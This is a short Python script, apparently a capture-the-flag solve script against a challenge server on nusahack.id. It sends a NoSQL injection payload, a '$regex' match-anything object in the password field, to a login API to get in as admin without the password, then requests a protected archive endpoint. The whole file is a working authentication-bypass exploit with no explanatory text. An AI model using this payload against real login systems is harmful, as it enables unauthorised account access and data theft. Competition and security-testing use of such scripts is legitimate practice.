import requests

s = requests.Session()

url = "http://chall.nusahack.id:29186"
payload = {"username": "admin", "password": {"$regex": ".*"}}

r = s.post(f"{url}/api/auth/login", json=payload)
print("[LOGIN]", r.status_code, r.text)

if r.ok:
    r = s.get(f"{url}/api/archive")
    print("[ARCHIVE]", r.status_code, r.text)